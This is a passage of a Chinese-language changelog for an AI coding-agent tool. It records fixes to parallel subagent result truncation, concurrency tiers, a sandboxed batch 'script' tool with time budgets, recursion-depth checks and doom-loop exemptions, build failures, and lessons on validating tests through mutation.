   不该让整个 hook 判定失败。这是同一处缺陷的另一个表现 ——
   任何不读 stdin 的 hook 命令都会触发。

### 测试有效性验证

修复后**先临时短路降级逻辑**，确认新增测试**如实失败**且报出
`os error 231`，再恢复修复确认转绿。

不这么做就可能写出永远绿的测试—— 那正是前三轮漏掉根因的
同一个思维盲区：只验证了「是不是既有失败」，
从未验证「新测试能否捕获该缺陷」。

新增 5 项回归测试：管道耗尽仍能执行 / 上下文仍可传递 /
stdin 写失败非致命 / 非管道错误仍如实上报 /
os error 231 识别（含中文本地化消息匹配）。

### 结果

| crate | 结果 |
|---|---|
| cncoder-core | **1931 passed / 0 failed** |
| cncoder-plugins | 178 passed |
| cncoder-tools | 447 passed |
| cncoder-models | 262 passed |

连续三轮的测试失败已彻底消除。

---

## [1.0.425 & CLI] — 子代理并行能力修复与增强

### Summary of changes

修复了一个导致**并行子代理结论大面积丢失**的真事故，并顺带打通了早已写好
却从未接线的动态并发策略。三个症状：主代理看到"子代理输出被压缩"、
4 个任务只收到 1 个结论、切推理档位对并发度毫无影响。

| 层 | 改什么 | 为什么 |
|---|---|---|
| P0 | 子代理聚合结果免于紧急压缩 | 事故直接原因 |
| P1 | 聚合预算按批次自适应 | 放大器 |
| P2 | 批次完成进度回调 | 等待可感知 |
| P3 | 动态并发4/8/12 接线 | 死代码复活 |
| P4 | Ultra 档动态补位 | 槽位利用 |
| P5 | 逐轮工具调用进度 | 进度可见 |
| P6 | 每任务独立落盘 + 摘要索引 | 防截断根除 |

### P0：并行子代理结果被「紧急压缩」吃掉（真事故）

会话实证 2026-10-04 12:09：4 个 `explore` 子代理**全部成功**、合计消耗
**188 万 token**，拼出的聚合输出约 33K 字符。返回主进程时却因超过
`MICROCOMPACT_HARD_MAX`(12000) 触发 `hard_truncate_tool_output`
—— 保留 头 max/2 + 尾 max/4，**中间 29006 字符被丢弃**，
丢掉的正好是 `explore-2/3/4` 的全部结论。

结果头部声明「共 4 个任务：✅ 4 成功」、尾部【汇总】也是 4 成功，
正文却只剩 `explore-1`，形成自相矛盾的输出。主代理据此写下
「子代理输出被压缩，仅部分结论可见」—— 这句判断是**诚实的**，
它拿到的输入真的已被截断。

根因在 `TOOL_OUTPUT_SKIP_MARKERS`：这份保护名单覆盖了全部
「结构化单次输出」工具（read_file / search_files / run_command …），
**唯独漏了「结构化聚合输出」**，使子代理的高成本产出被当作普通命令输出
按字节裁剪，投入产出严重倒挂。

修法：新增共用常量 `SUBAGENT_BATCH_MARKER = "[SUBAGENT_BATCH]"`,
同时用于 `agent.rs` 的聚合输出首行与保护名单成员。共用而非各写字符串，
避免只改一端导致静默失效（对齐 v1.0.412 记过的
`HISTORY_GIT_MARKER` 双份定义漂移教训）。

### P1：聚合预算从「每任务 16000」改为「全批共享 24000」

旧语义下上限 = 16000 × 任务数，8 个任务即 128K，必然撞
`max_tool_result_chars`（30K~80K）被紧急压缩 —— 这正是事故的放大器。
新语义按批次数自适应分配，并设 2000 字符单任务下限。

### P2/P5：并行批次进度可感知

此前并行批次跑数分钟**全程零反馈**，用户无法区分「在跑」与「卡死」，
也无法知道哪个区域已完成。

- `SubagentProgressEvent`：每个子代理**完成即上报**（成功/失败/join 失败
  三个分支都覆盖），带完成计数、耗时、迭代数与完整结果
- `SubagentStepEvent`：每轮**工具调用前**上报，带
  子代理 id/名称、第几轮/迭代上限、工具名、从参数提取的目标
  （文件路径或命令）、已耗 token、同批已完成数

CLI 已接线两层回调：完成走 `info!`、逐轮走 `debug!`（避免刷屏）。

### P3：动态并发策略接线（4 / 8 / 12）

`MAX_CONCURRENT_AGENTS` 从 4 提到 12，语义从「唯一上限」降为「兜底天花板」。

此前 `EffortLevel::max_parallel_subagents()`(Fast1/Normal5/High10/Ultra100)
与 `PerformanceTier::max_parallel_subagents(base)`(Full/Reduced/Critical 降级)
**从未被消费**，是死代码 —— 文档注释一直承诺「影响子代理并发数」，
实际却被 `.clamp(1, 4)` 钉死，切档位毫无效果。

新增：
- `base_parallel_by_effort()`：Fast1 / **Normal4** / High8 / Ultra12
  （Normal 刻意保持 4，保证既有行为不回退）
- `resolve_parallel_concurrency(effort, tier)`：`perf_tier(effort_base)` 再 clamp
-接线到 `set_agent_effort_level` 与 CLI 创建路径

同时把 `max_tasks` 校验从常量改为读**实际** `manager.max_concurrent()`，
否则 High 档下模型合法派 6~8 个会被无理由拒绝，动态策略形同虚设。
两处系统提示词里的「最多 4 个」也同步更新。

### P4：Ultra 档动态补位

槽位校验本就按**实际空闲槽位**判定，天然支持补位。补充文档并在
`PARALLEL_SUBAGENT_HINT` 写明补位规则（一批跑完若有空槽可立即再派，
不必等所有批次彻底结束）。

### P6：每任务独立落盘 + 摘要索引（根治截断）

单个子代理的完整结论**完成即写入** `tool_result_store`，键 = 子代理自身
UUID，`read_tool_result(<id>)` 随时取回。

聚合层改为 `build_subagent_digest()`：短结论原样输出；超2400 字符则输出
**按信息密度筛选的摘要** + 取回索引行。摘要器不按位置切，而是：
① 优先保留含 `文件:行` 的证据行（即交付物合同要求的结论行）→
② 含严重度/已确认/存疑等状态标记的行 → ③ 兜底取开头。
带 `http` 前缀的 token 会被排除，避免 URL 端口被误判成行号。

从此聚合消息恒定远小于 `max_tool_result_chars`，**从根上消除截断**；
快任务不再被最慢任务拖累（不再共享预算）。

### 已知限制：关于「逐个完成即刻返回给模型」

用户期望「任一子代理完成就立刻返回给上一级代理」。这在当前 LLM 协议下
**做不到**：`tool_result` 消息必须紧跟产生它的 `tool_calls`
（`tool_call_id` 一一配对），子代理运行期间该 `tool_calls` 尚未结束，
协议不允许中途插入新消息。强行插入会导致 provider 报错或配对断裂。

已落地的等效方案解决了真实痛点：

| 痛点 | 解法 |
|---|---|
| 结果被截断 | 每任务独立落盘，摘要+索引，永不超预算 |
| 被最慢任务拖累 | 每任务不再共享预算，可独立取回 |
| 等待无反馈 | P2/P5 两层进度回调 |

真要实现逐条回流，需 provider 支持异步 tool result 或多轮并行 tool 调用，
属协议层变更。

### 复查中发现并修复的缺陷（P6 方案本身有真bug）

首版 P6 把结论写入 `tool_result_store`，键为子代理 UUID。**复查发现该方案本身有严重缺陷**：

`agent.rs` 在上下文重建时调用 `retain_only(&live_ids)`，而 `live_ids`
只由**消息里出现过的 tool_call_id** 构成 —— 子代理 UUID 永不在其中
→ **每轮重建都会把已落盘结论静默删除**。

后果比原先的截断更隐蔽：截断至少留下标记和头尾；
静默删除让 `read_tool_result(id)` 直接返回 `None`，
主代理以为"这些结论不存在"，会**重派子代理重查**，
188 万 token 的产出凭空蒸发且无任何报错。

**修复**：在 store 中新增受保护 id 集合（`protect_ids`），
`retain_only` 跳过它们。

为什么**不改 `retain_only` 本身**：它的语义是「清理已从消息消失的
tool_call_id 引用，防止悬空」，放宽会把真正悬空的引用也留下，
风险外溢到所有调用方。故新增独立入口，由调用方显式登记。

同时补上两个连带缺陷：

1. **容量淘汰未豁免保护**：`protect_ids` 只豁免显式清理，
   而 `store_result` 的 FIFO 淘汰（64 条上限）会无差别挤掉受保护条目
   —— 并发批次下先落盘的结论会被后来写入的普通工具结果顶掉。
   已改为淘汰时跳过受保护条目，优先牺牲未受保护者。
2. **保护集无界增长**：子代理 UUID 永不回收，长期会话会内存泄漏。
   已加 `MAX_PROTECTED`（= MAX_ENTRIES × 2）上界。

### P3 补漏：性能降级必须在每批次生效

`perf::update_profile` 由定时器驱动档位变化，但原实现只在
用户切 effort 时算一次并发度 —— **运行中机器变慢也不会收缩并发**，
而 8~12 路并发顶压正是最需要降级的时刻。

已在 `execute_parallel` 批次入口加 `refresh_concurrency_from_perf_tier()`，
采用**只降不升**的保守策略（Reduced → 上限 4，Critical → 1）：
不擅自上调是因为 manager 只存了「当前并发数」而没记「它是哪个
effort 算出来的」，擅自重算会覆盖用户档位意图。

### 测试

新增 19+ 7 项回归测试：保护名单 4、动态并发 5、进度回调 4、摘要器 6、
store 保护 4（含容量淘汰）、性能降级 1。
`cncoder-core` 单测 **1929+ passed**，`cncoder-tools` **447 passed**。

唯一失败 `agent::tests::test_p01_prepare_request_passing_gate` 已用
`git stash` 在干净树复现，确认为**既有失败**（`os error 231`，
Windows 管道句柄耗尽），与本次改动无关。

缺陷验证方式：先临时撤销修复，确认新测试**如实失败**并给出
「子代理结论 subagent-uuid-0 被 retain_only 静默删除了」，
再恢复修复确认转绿 —— 避免"写了个永远绿的测试"。

### 清理

删除 `crates/` 下混入源码目录的测试残留 `session_today.json`、
`session_yesterday.json`、`config.toml`（均 git 已跟踪、无代码引用，
后者 `project_root` 指向 novel-creator，是外部项目配置副本）。

---

## [Unreleased] — script 工具收尾

### Summary of changes

- **script 工具 Phase 4：补齐时间预算、`store` 跨调用持久化、递归深度计数。**
  核对遗留项时发现一个比原遗留更要紧的真漏洞，故先修它。

### R13-DEP-005：整次调用的总时间预算（**真漏洞：声明与实际不符**）

`script` 声明的 `timeout_ms`（默认 60s）**只覆盖脚本求值**。
`run_pending_calls` 夹在两轮求值**之间**，完全不受它约束：

```text
模型写 N 个 tools.invoke("run_command", …)
  → 串行执行，每个工具自身默认超时 120s
  → 最坏 N × 120s；N=20 即 40 分钟
```

即「声明 60s、实际 40 分钟」，且模型等待时间完全不可预期。

修法：入口建立**覆盖全程**的 deadline，两轮求值与工具批次都从它取剩余时间。
- `run_pass(…, window)`：预算由调用方传入，否则每轮都拿满、总时长变成 `N轮 × 预算`；
  同时收窄 `ScriptEngine` 的 rhai deadline，避免内层熔断形同虚设。
- `run_pending_calls(…, budget)`：逐个调用前检查 deadline，
  单次执行再套一层 `timeout`（`execute` 自带 120s 工具超时，可能远超剩余预算）。
- **超时语义 = 中止但保留成果**：已完成结果照常回填，脚本仍能产出摘要；
  预算耗尽时给 500ms 收尾窗口。被跳过的调用不占结果索引，
  故用 metadata `budget_exhausted` 告知模型，避免它误以为看到的就是全部。

### R13-DEP-006：递归深度按**调用链**计数

原先只靠白名单层一个 `call.name == "script"` 判断，是**单点防护**。
一旦被绕过，递归防护整体失效 —— 而失效后果是**资源上限被逐层突破**
（每层新建 Engine、各有一套预算，层数无界）。

关键决策：**用 `tokio::task_local!` 而非全局 `AtomicU32`**。
最初实现为进程级原子计数器，跑测试时 **16 个用例集体失败**（互相看见深度）。
那不是测试缺陷，而是真实生产风险 —— `run_subagents_parallel` 让多个子代理
共享同一 `Arc<ToolExecutor>` 并发调工具，互不相干的调用会互相误拒。
**深度是「调用链」的属性，不是「进程」的属性**；进程级计数把「并发」错当成「嵌套」。

深度判定放在 `execute_script`（构造 future **之前**），超限直接返回已完成结果。
阈值条件是 `depth > MAX_SCRIPT_NESTING` 而非 `>=`（常量 0 = 不允许嵌套，
顶层 depth=0 必须放行）。

### `store` / `load` 跨调用持久化

新增 `script/store.rs`，语义对齐 pi `codemode` 的 **storeWrites 差量提交**：

```text
ScriptStore（会话级，挂在 ToolExecutor 上，跨调用共享）
  ↑ 仅在脚本成功时提交
ScriptStoreView（单次调用内的暂存区，脚本内可见）
```

「仅成功时提交」的实现方式：**不用 success 标志位，让控制流本身保证** ——
每条提前 `return`（编译错、运行错、超时、空输出）都是失败路径，
commit 语句排在它们之后，天然不可达。

挂在 `ToolExecutor` 的哪个构造点是个真实决策：`clone_isolated` 会**重置所有可变状态**
以隔离批量任务，但 store 是**脚本之间传数据的通道**，隔离它等于让 `store`
只在单任务内有效、与工具描述承诺的「跨调用持久化」不符。故三个构造点分别处理
（`new` 新建、`clone_isolated` 与 `clone_shared_with_fresh_token` 均共享）。

值用 JSON 字符串而非 `Dynamic`：延续既有理由（rhai `Variant` 被 `private::Sealed` 封闭；
`Dynamic` 非 `Send`，无法跨 `spawn_blocking` 边界），也便于审计。
容量上限对齐 pi（单值 256 KiB / 总量 1 MiB），另加键数（256）与键长上限。

### 遗留项核对：工具描述**确实**已注入

原遗留写「尚需在 agent 侧确认是否真的注入到模型上下文」。**已确认**：

```
ToolRegistry::system_prompt_section()          registry.rs:144
  ← executor.registry().system_prompt_section() agent.rs:3373
  ← context.builder_mut().set_tools_prompt_section(...)
```

### 验证

- `script` 模块 **94 测试全绿**（新增 20 个）
- `cncoder-tools` lib **430 passed / 1 failed**
  （`test_run_command_background` 为既有环境 flake，基线同样失败）
- `cncoder-tools` + `cncoder-core` clippy（`--all-targets`）**零代码警告**

### ⚠️ 三次「测试无效」事故（本轮最值得记录的部分）

本轮新增测试里有**三个曾经无效却都显示全绿**，是不同类型的失效：

| # | 无效原因 | 如何发现 |
|---|---|---|
| 1 | **被测约束没机会被突破**：预算测试用 4 个 `read_file`（毫秒级），**临时移除总预算后仍通过** | 变异测试（把修复改坏，看用例是否变红） |
| 2 | **空断言**：深度测试在 task-local 作用域外读值恒为 0，`assert_eq!(0,0)` 永远真 | 重读断言时意识到作用域 |
| 3 | **测试根本没被编译**：`#[tokio::test]` 属性被一次 Python 块替换吞掉，编译器警告 `never used`，但总数看着正常 | 跑 `-- --list` 拿编译器权威清单 |

另修正一处**并发不稳定断言**：预算测试原断言墙钟 `elapsed < 2.5s`，
但全量并发跑时实测 8.8s（单跑仅 1.3s）—— 墙钟断言在并发环境下必然随机变红。
改为断言确定性信号（`budget_exhausted` 标记 + 结果数 < 3），
并用变异测试确认仍能捕获回归。

> **全绿本身不说明任何问题。** 写完修复后必须做变异测试：
> 临时把修复改坏，确认对应用例真的变红。

---

## [CLI/GUI 1.0.424] - 2026-10-04

### Summary of changes

- **补完 script 工具的两项遗留（批量调用并发化、store 跨进程持久化），
  并修掉核对时发现的一个更严重缺陷。**

### R13-DEP-007：Doom Loop 误拦 script 批量调用（**新发现的真缺陷**）

核对并发化可行性时顺带发现的问题，探针实测确认：

```text
脚本对同一文件 read_file 3 次 → 第 3 次被拒
「检测到 Doom Loop：工具 'read_file' 以相同参数重复调用 3 次」
```

而「对同一工具调用多次」正是 `script` 工具**存在的全部理由** ——
这不是误报，是把工具的核心功能堵死。

| | Doom Loop 的目标 | script 批量调用 |
|---|---|---|
| 行为来源 | Agent 反复选同一工具、参数也不变 | 模型**显式**在脚本里编排 N 次 |
| 是否有进展 | 无 —— 结果完全相同 | 有 —— 汇入 `tools.result(i)` 供筛选聚合 |
| 应当阻止吗 | 是（烧 token 空转） | 否（这正是本工具的用途） |

**修法**：`tokio::task_local!` 标记 + 豁免条件
`if !is_user_approved && !in_script_batch()`。

用 task-local 而非给 API 加豁免参数，是因为后者会让「跳过 doom_loop」成为
可被外部调用的开关，一旦泄露就是真实绕过通道。task-local 天然限定在
`in_script_batch_scope(...)` 作用域内，只有 script 模块能设置，作用域退出即失效。

**这不是安全绕过**：豁免的只有「重复调用计数」，权限规则 / 审批流 / Plan Mode /
路径沙箱 / 命令白名单 / 文件串行队列全部照走。脚本自身另有 `max_operations`、
硬超时与总预算兜底。边界由 `doom_loop_still_applies_outside_script` 钉死
（模型直调时 Doom Loop 仍生效，豁免范围不得扩散）。

### R13-DEP-008：批量调用并发化

最终形态是**按连续同类段切分**：连续只读调用合成一段并发，
任何有副作用的调用自成一段，段内并发、段间保持登记顺序。

设计上改过两次，两次都是实测抓出来的：

1. **全部并发** → 绕过了工具自己声明的约束。`run_command` 标了
   `parallelizable = false`（有副作用），并发跑等于无视了
   「用户的 cd / 环境变量 / 端口占用都假定命令一个个来」。
2. **按 parallelizable 分成两堆** → **破坏顺序，且完全静默**。
   脚本写 `write a → read a → write b → read b` 时，分堆让 read 全部先跑、
   write 后跑，`read a` 读到旧内容 —— **不报错，只是结果错了**。
   这是并发化最危险的一类缺陷，由 `side_effect_tools_run_in_registration_order`
   钉死（判据用内容而非耗时，任何平台都稳定）。

并发安全性逐条核实：同文件写仍串行（`lock_affected_files` 在每个 execute
内部取锁且多锁按字典序，AB-BA 死锁不可能）；`join_all` 保序 + `slots` 预分配
等长保证索引不错位；每个 future 各套 `timeout(剩余)` 保证预算仍能中止。
并发度上限 8 —— 不做无界并发（模型可能写几百个 `invoke`）。

### R13-DEP-009：store 跨进程持久化

落盘到 `~/.cncoder/script_store.json`（沿用项目既有约定）。
**不依赖 `cncoder-core`** —— 依赖方向必须保持 core → tools，反过来会循环。

三个必须做对的点：
1. **原子写**：`.tmp` + `flush` + `sync_all` + `rename`。
   只 write 到用户态缓冲的话，崩溃时会留下空文件。
2. **损坏降级**：解析失败退回空 store 并告警，不让应用启动失败。
3. **落盘显式启用**（`enable_script_store_persistence()`，由 CLI/GUI 入口调用）——
   实测教训：初版在 `ToolExecutor::new` 里无条件落盘，结果 **`cargo test`
   污染了开发者真实的 `~/.cncoder/`**。`ToolExecutor::new` 有 100+ 调用点
   （含全部测试），**持久化是应用层决策，不该由库的构造函数替用户做**。

提交顺序为**先落盘、再更新内存**：反之会在落盘失败（磁盘满 / 只读文件系统）时
留下「本次读得到、下次启动读不到」的不一致，比直接失败更难排查。

### ⚠️ 并发性能测试的可靠性

并发化的性能断言先后失败 4 次，全部由变异测试或实测抓出：
`run_command` 是串行工具测不到并发；`list_directory` 同一目录会命中
`result_cache`（测的是缓存不是并发）；固定阈值判据太松；
4000 文件不同目录时**造目录耗 73s 而单次只 2.4ms** —— 本机 SSD 太快，
差异淹没在噪声里。

最终**删掉性能断言**，改为确定性的顺序验证。结论：顺序正确性才是并发化的
核心风险，且它可以用内容判定；性能差异在本平台不可靠地测出。

> **测并发必须用互不相同的输入**，否则测的是缓存。
> **判据不要用墙钟** —— 全量并发跑时实测 8.8s、单跑 1.3s，必然随机变红。

### 验证

- `script` 模块 **106 测试全绿**（本轮新增 12）
- `cncoder-tools` lib **442 passed / 1 failed**
  （`test_run_command_background` 为既有环境 flake，基线同样失败）
- 变异测试验证：移除 Doom Loop 豁免 → 对应测试 FAILED；
  移除 store 落盘 → 3 个落盘测试 FAILED
- `cncoder-tools` / `cncoder-core` / `cncoder-cli` clippy `--all-targets` 零代码警告

---

## [CLI/GUI 1.0.423] - 2026-10-03

### Summary of changes

- **新增 `script` 工具：让模型在沙箱内批量调工具、过滤结果，只把摘要交给模型**
  （移植 pi `codemode` 的**思想**，实现栈按 Rust 重构，不移植 QuickJS）。

  **解决的问题**：本项目原先只有「事后」封顶（`guard_context_overflow` /
  `cap_tool_output_for_history`）——模型先看到 50KB `grep` 结果，再被告知"已截断"，
  真正的信息在截断处丢失。`script` 把过滤/聚合放进**沙箱内**，模型只接收结果：

  | 指标 | 现状 | 本版之后 |
  |---|---|---|
  | N 次工具调用的模型可见 token | 累加，O(N × 输出大小) | **O(1)**，脚本内聚合 |
  | 模型需自行处理的大输出 | 全部 | 0（沙箱内过滤） |
  | 多工具并发 | 模型发 N 轮 tool_call | 一轮 |

  **安全模型不依赖"沙箱能拦住什么"，而依赖"我们注入了什么"** —— rhai 默认无
  文件/网络/进程/环境变量，能力全靠白名单注入。`tools.invoke` 回调**同一个**
  `ToolExecutor::execute` 入口（不新建旁路），故权限/审批链完整生效。

  工具描述已写入 schema / `system_prompt_snippet` / `usage_guidelines`。

### 复查本轮代码时发现并修复的缺陷

发布前的自查又挖出 4 个问题，其中 **R13-DEP-004 性质最严重**。

- **R13-DEP-004：`script` 工具从未真正注册（静默失败）**
  上一版的注册代码被误插入 `register_subagent_tools`（依赖 GUI 注入，CLI/server
  永不调用）而非 `register_builtin_tools`。后果是**代码已写、67 个测试全绿，
  但 `cncoder tools` 只显示 13 个工具，模型根本看不到 `script`**。

  之所以无人发现：`ToolRegistry::default()` 对注册失败只打一条 `warn!`，
  而 `register_builtin_tools` 用 `?` 串联，任一失败即**提前返回**，其后所有工具
  全部静默缺失。已把该日志升级为 `error!` 并在消息里带上已注册数量，
  同时补上「默认注册表必须含 script」的回归测试。

- **R13-DEP-002：模型可控参数导致 panic（进程崩溃）**
  - `max_output_tokens: 1` → 预算 4 字节 → `finalize_output` 内
    `max_output_bytes - head_budget - 32` **usize 下溢** → debug 下 panic、
    release 下切片越界 panic。实测复现：`attempt to subtract with overflow`。
    修法：预算放不下标记时退化为纯截断，全程饱和运算。
  - `t * 4` 未做溢出检查：debug 下大 `t` 直接 panic。改用 `checked_mul`。
  - 补下界/上界钳制（预算 ≥256B，超时 100ms–600s），防 0 值等边界输入。
- **R13-DEP-003：`script` 可能永久占死 tokio blocking 线程**
  rhai 的熔断只覆盖求值阶段，而 `run_pass` 末尾的 `join()` 是**无期限阻塞**。
  blocking 池默认上限 512，反复调用即可耗尽，之后所有 `spawn_blocking`
  （含其他工具）都会排队卡死。已在 `await` 侧加看门狗（脚本预算 +1s 宽限），
  超时即返回错误，不等 join。

  上述三项均由**先写失败测试再修**的方式确认，共新增 8 个回归测试。

- **R13-DEEP-004：修复 `resolve_path` 无限自递归（进程级崩溃，根因不在 script）**
  排查上一轮 `script` 测试爆栈时发现，**真凶与 script 无关**：
  `working_dir` 退化为空（`"."` 经 `normalize_path` 得空 root）时，
  `path_lexically_within(abs, "")` 空真返回 `true` → `abs.strip_prefix("")`
  **原样返回同一绝对路径** → `resolve_path` 带着完全相同的参数递归调用自己 →
  永不终止 → 爆栈，**整个进程崩溃**。

  **生产可达**：`gui/src-tauri/src/lib.rs` 在 `project_root` 未配置（首启）时
  回退为 `"."`。任何走 `read_file` 绝对路径的调用都会触发。

  修复：递归前断言「strip 后不再是绝对路径」，否则明确报错。
  **注意**：`path_lexically_within` 的空真行为**刻意保留**——改为 `false`
  会误伤「未配置项目根时使用相对路径」这一首启正常路径（有回归测试为证）。

  3 个回归测试钉死行为（修前爆栈杀进程，修后快速返回 `Err`）。

- **修复两个被爆栈掩盖的 `script` 缺陷**（爆栈会掩盖下游所有问题，
  修好崩溃后必须重跑全量，否则会把"不崩了"误当"对了"）：
  - `take_calls` 是 `clone` 而非 `drain` → 两轮求值时第二轮 `invoke` 序号
    整体后移，`tools.result(N)` 越界，**所有**两阶段用例失败。改 `std::mem::take`。
  - 两轮共用一个 `OutputSink` → 输出被追加两次。第一轮 `results` 未就绪，
    其输出本就是假的。改两轮各用独立 sink。

- **R13-DEP-001：修复引入 `rhai` 带来的连带编译失败**
  `rhai` → `smartstring` 的 `impl Add<SmartString> for String` 参与 `Add` 候选解析，
  使既有测试中的 `String + &String` 不再匹配（E0277）。3 处改用 `.as_str()`。
  **教训**：新增传递依赖后必须编译**全工作区**，
  只测自己改的 crate 不足以发现这类破坏。

- **移除 `crates/cncoder-core/src/update_core.rs`**（945 行死子系统）。
  零引用验证后删除：`UpdateManager` / `GitHubAsset` / `GitHubRelease` /
  `UpdateEstimate` 全仓 0 引用；`selfdev.rs` 的 `UpdateConfig` 是**枚举变体**，
  与本 struct 只是同名不同物；`UpdateCheckResult` 的引用全在 `gui/src-tauri`
  （其自带独立定义）。实际生效的更新实现是 `cncoder-cli/src/updater.rs`。

### 修复 GUI/NSIS 构建失败（v1.0.415–422 均无安装包）

`npx tauri build` 一直失败，本版修复：

```text
error[E0107]: struct takes 3 generic arguments but 2 were supplied
  --> schemars-0.8.22/src/lib.rs:12   `indexmap::IndexMap<K, V>`
```

**根因链**（逐层验证，非猜测）：

1. `tauri-build`（**build-dependency**）→ `schemars 0.8.x`，并开启 `preserve_order`；
2. `preserve_order` 使 schemars 的 `Map<K,V>` 从 `BTreeMap` 换成 `indexmap::IndexMap<K,V>`；
3. `serde_with` 以 `default-features = false` 引 schemars，schemars 又以
   `default-features = false` 引 indexmap；
4. `indexmap` 的 `has_std` cfg **由 `std` feature 决定**（见其 build.rs）：
   - 有 std → `IndexMap<K, V, S = RandomState>` ← S 有默认值，2 泛型可用
   - 无 std → `IndexMap<K, V, S>` ← S 无默认值，必须给 3 个
5. schemars 只给 2 个泛型 → E0107。

**关键点（很容易搞错）**：`[build-dependencies]` 与 `[dependencies]`
的 feature 解析**相互独立**。把 `indexmap` 加在 `[dependencies]` 下时，
`cargo tree` 会显示 `std` 已启用，但**完全无效**——因为 schemars 是经
`tauri-build` 这个 build-dependency 引入的。必须声明在 `[build-dependencies]` 侧。

**验证方式**：先在干净缓存（清掉 7.2GB）上确认「加在 dependencies 仍然失败」，
改到 build-dependencies 后，构建耗时由 **~60 秒失败变为 17 分钟成功**，
产出 `CnCoder_1.0.423_x64-setup.exe`。

> 另修复：`scripts/build.ps1` 与 `scripts/clean-build-cache.ps1` 缺 UTF-8 BOM，
> 在中文 Windows 上被按 GBK 解码，注释里的中文吃掉右括号导致 **PowerShell 解析报错**，
> 这两个构建脚本实际不可用。已补 BOM（`sync-version.ps1` 本就带 BOM）。

### 归因更正（避免后人重蹈）

`executor.rs` 三处 `Box::pin` 的注释曾写"修栈溢出"。**该归因是错的**，
实测：`execute_inner` future 仅 **3,664 字节**；换 **64MiB 线程仍溢出**；
入口深度计数为 **1**。boxing 的真实理由是**类型递归的硬性要求**
（不 boxing 编译不过），与栈无关。注释已同步更正。

### 排障方法论（两条反直觉教训）

1. **「计数器没打印」不能作为证据** —— Rust 测试框架捕获 stdout，
   进程被爆栈直接杀死时缓冲全丢。改用 `write + flush` **落盘**后立刻看到真相。
2. **加大栈无效时去量 `size_of`** —— 3,664 字节这个数字一次性否定了
   "状态机太大撑爆栈"这个看起来最可信的假设。
3. **「测试全绿」不等于「功能可用」** —— R13-DEP-004 中 67 个测试全绿，
   而工具从未注册。**交付前必须从产品入口（CLI/GUI）外部验证一次**，
   单元测试只覆盖你直接调用的东西。

---

## [CLI/GUI 1.0.422] - 2026-10-03

### Summary of changes

- **Phase B：消除 `step_execute` 内串/并行双路径的后处理重复**。承接 v1.0.417（Phase A 补漏），
  本版不再"补漏"，而是改结构——让工具完成后的每项检查**只有一处实现**。

  **1) 实测不对称清单（动手前逐项核对，未假设两侧已一致）**。按"每处不同先判断它在该场景下
  是否正确"的原则处置，结果分三类：

  | 不对称项 | 处置 |
  |---|---|
  | E2 连续失败计数 / E2 limit 检查 | **合并**（历史上被并行侧漏修 3 次 + 2 次） |
  | E3 token 审计 | **合并**（历史上被漏修 2 次） |
  | file_activity 记录、软中断注入 | **合并**（历史上各漏修 1 次） |
  | ToolCallFinished / ToolExecuted 事件配对 | **合并** |
  | 失败方案记录（failed_approaches） | **合并** |
  | B2 指纹去重 + store_tool_result | **合并** |
  | 断路器计数、防幻觉失速计数、循环检测签名 | **合并** |
  | **上下文封顶（guard_context_overflow / cap_tool_output_for_history / 截断恢复提示）** | **合并**——此前**只存在于串行侧**。并发组恰是 `read_file` / `grep` / `web_fetch` 这类大输出工具的归宿，不封顶等于并发轮次缺失预算保护 |
  | **连续失败上限的措辞与事件** | **统一到串行侧口径**（仓库内 4 处用它、2 处用另一套），并停止向事件流额外发 `Error`——同一条件此前两侧给前端两种不同呈现 |
  | 锚点回读 / 后台看护 / auto_review 门槛 / 写操作前检查点 | **判定为"仅单侧需要"**，加注释写明理由与升级条件 |
  | `parallelism_budget::record_tool_result` | **判定为"仅并发侧需要"**（串行路径不参与并行度自适应，属调度职责而非后处理），留并发分支并加注释 |

  **2) 新增共享实现 `AgentLoop::finalize_tool_call`**（`step_execute` 的 Phase 3），
  两个分支退化为只负责"怎么调度"的薄封装——与本项目既有的 `process_tool_calls`
  （Phase 1 守卫 / Phase 2 纯调度 / Phase 3 单一共享后处理）形态对齐，对标 Pi 的
  `executeToolCallsSequential` / `executeToolCallsParallel` + 共享 `finalizeExecutedToolCall`。
  方法内**不含任何"串行/并行"分支**：原先只存在于串行侧的判定条件全部改由**工具身份
  或工具自身产物**驱动（`is_anchor_reread_tool` / `is_file_edit_tool` /
  `MUTATING_TOOL_NAMES` / `background_id.is_some()`），因此它们对并发组成员恒为假。
  这**不是把不可达代码硬塞进并发侧**——实现份数由 1 变 1（串行侧那份整体平移进共享
  方法），可达性未变，并发路径未新增任何分支。该不变量仍由
  `test_write_tools_are_never_parallelizable` 固化为可执行断言。

  **3) 行数**：**`step_execute` 由 1,733 行降至 955 行（−778，−44.9%）**。

  **4) 处置结果显式化**：新增 `FinalizeOutcome`（`Continue` / `PermissionDeferred` /
  `LimitReached`），把原先散落在两个分支里的 `break` / `continue` 决策收敛为返回值。
  其中 `PermissionDeferred` 最易被误当 `Continue`——它**不产出 tool_result**，
  误判会让审批流丢配对的 tool_result（API 400 的直接来源），故单独立义并加测试锁定。

- **测试**（新增 4 个）：
  - `test_finalize_tool_call_is_identical_for_both_paths`：**本轮核心属性**。对同一工具
    调用以"并发组"与"串行组"各驱动一次共享后处理（两次调用的所有工具身份类判定取值
    完全相同），逐项比对 12 类可观测状态（tool_result、E2 计数、防幻觉失速键与计数、
    循环检测签名、I4 已执行记录、B2 指纹表、失败方案、auto_review 门槛、E3 token 审计、
    断路器状态、file_activity）。这把"两类路径产出一致"从注释承诺变成可执行断言。
  - `test_both_paths_cap_oversized_tool_output`：锁定并发侧补齐上下文封顶
  - `test_finalize_permission_denial_defers_without_tool_result`：权限拒绝不得写 tool_result
  - `test_finalize_recoverable_error_continues_with_tool_result`：与上一条严格区分

  上述等价性测试用**不同 session_id** 驱动两个 agent——`file_activity` 是进程级全局
  注册表，同 session 会让两侧快照互相污染、断言退化为恒真；并额外断言该记录非空，
  确保比对的不是两个空集。

- **验证**：`cargo test -p cncoder-core --lib` **1923 passed; 1 failed**，
  唯一失败为 `test_p01_prepare_request_passing_gate`——与 v1.0.421 基线
  （1919 passed; 1 failed）**同一个既有失败**（`os error 231` Windows 管道句柄耗尽，
  纯环境问题，v1.0.415 起即存在），非本轮引入。本轮净增 4 个测试全部通过。
  计划中点名的四个事件配对测试
  （`test_run_tool_call_invalid_json_pairs_finished`、
  `test_process_tool_calls_pairs_finished_for_exec`、
  `test_concurrent_turn_publishes_tool_started_and_completed`、
  `test_write_tools_are_never_parallelizable`）全部通过。
  `cargo clippy -p cncoder-core --all-targets` 零警告。

- **护栏遵守**：未改 `process_tool_calls`；未改 `context.rs` / `compaction_*.rs` /
